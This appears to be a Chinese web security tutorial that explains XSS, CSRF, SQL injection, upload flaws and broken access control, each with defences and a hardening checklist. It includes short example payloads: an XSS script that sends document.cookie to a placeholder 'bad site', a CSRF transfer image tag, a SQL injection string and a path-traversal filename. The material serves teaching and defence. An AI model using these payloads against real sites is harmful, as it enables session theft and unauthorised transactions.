# Web 安全攻防

> 知道自己怎么被打，**才知道怎么防。**

::: tip 前置知识
先看 [网络安全进阶](69-net-security.html)、[密码学入门](175-crypto.html)。
:::

## 一、XSS（跨站脚本）

**把脚本塞进你的页面，在别人浏览器里执行。**

| 类型 | 说明 |
|---|---|
| 存储型 | 存进数据库，谁看谁中 |
| 反射型 | 骗你点链接 |
| DOM 型 | 前端 JS 自己写进去的 |

```html
<!-- 用户评论里提交 -->
<script>fetch('http://坏站/?c='+document.cookie)</script>
```

**防护**：

```js
// ✅ 用 textContent
el.textContent = userInput

// ❌ 用 innerHTML
el.innerHTML = userInput
```

::: danger Vue 的 v-html
`v-html` 会直接渲染 HTML。

**用户输入绝对不能进 `v-html`。**
:::

## 二、CSRF（跨站请求伪造）

**借用你的登录态，替你发请求。**

```
你登录了银行 → 访问坏网站
坏网站自动提交：<img src="http://bank/transfer?to=坏人&amount=1000">
浏览器带着你的 Cookie 发出去 → 转账成功
```

**防护**：

| 方法 | 说明 |
|---|---|
| CSRF Token | 表单里带一个随机令牌 |
| SameSite Cookie | `SameSite=Strict` |
| 校验 Referer | 检查来源 |
| 关键操作二次验证 | 输密码/验证码 |

## 三、SQL 注入

```js
// 危险
`SELECT * FROM user WHERE name = '${name}'`

// 输入：' OR '1'='1
// 变成：WHERE name = '' OR '1'='1'  → 查出所有用户

// 安全：参数化
db.query('SELECT * FROM user WHERE name = ?', [name])
```

::: danger 永远不要拼 SQL
**参数化查询是唯一的正确做法。**

过滤关键字不靠谱（有各种绕过）。
:::

## 四、文件上传漏洞

| 风险 | 说明 |
|---|---|
| 传 webshell | 传个 `.php` 上去执行 |
| 路径穿越 | 文件名写 `../../etc/passwd` |
| 覆盖文件 | 同名覆盖配置文件 |

**防护**：

```
□ 白名单校验 MIME（不只看扩展名）
□ 重命名文件
□ 限制大小
□ 存到非执行目录
□ 图片重新编码（去掉恶意内容）
```

## 五、越权

**改了 ID 就能看别人的数据。**

```
GET /api/order/1001   ← 你的订单
GET /api/order/1002   ← 别人的？服务器有没有校验？
```

**防护**：每个请求都校验"这个资源属于当前用户吗"。

::: warn 越权是最常见的高危漏洞
很多人只做"登录校验"，忘了"归属校验"。
:::

## 六、其他常见问题

| 问题 | 说明 |
|---|---|
| 敏感信息泄露 | 报错把堆栈/配置返回给前端 |
| 弱口令 | 后台 admin/123456 |
| 未授权访问 | 接口没鉴权 |
| 目录遍历 | 能列出文件列表 |
| 依赖漏洞 | 用的库有已知 CVE |

## 七、防御清单

```
前端：
□ 不用 innerHTML 渲染用户输入
□ 不把 token 放 localStorage（如果怕 XSS）

后端：
□ 参数化查询
□ 输出转义
□ 每个接口都鉴权 + 校验归属
□ 文件上传严格校验
□ 错误信息不暴露细节
□ 限流防爆破

运维：
□ HTTPS
□ 关掉目录列表
□ 隐藏版本号
□ 定期更新依赖
```

## 八、怎么检查自己的站

```
□ 在输入框里试 <script>alert(1)</script>
□ 改 URL 里的 ID，看能不能看别人数据
□ 拿掉 token 请求，看是否被拒
□ 上传一个 .txt 改成 .jpg 试试
□ 看响应头有没有安全头
```

## 九、安全响应头

```nginx
add_header X-Content-Type-Options nosniff;
add_header X-Frame-Options SAMEORIGIN;
add_header Content-Security-Policy "default-src 'self'";
add_header Strict-Transport-Security "max-age=31536000";
```

## 十、一句话总结

```
输入都不可信
输出都要转义
每个请求都要鉴权
每个资源都要校验归属
```

## 下一步

合规那些事：[等保与合规入门](177-compliance.html)。

## 相关

- [文件上传漏洞](sec-upload.html)：前端校验等于没有，黑白名单差在哪
- [WebShell 与后渗透](sec-webshell.html)：上传成功后会发生什么
- [文件格式转换](ref03-convert.html)：上传功能常见绕过与格式限制
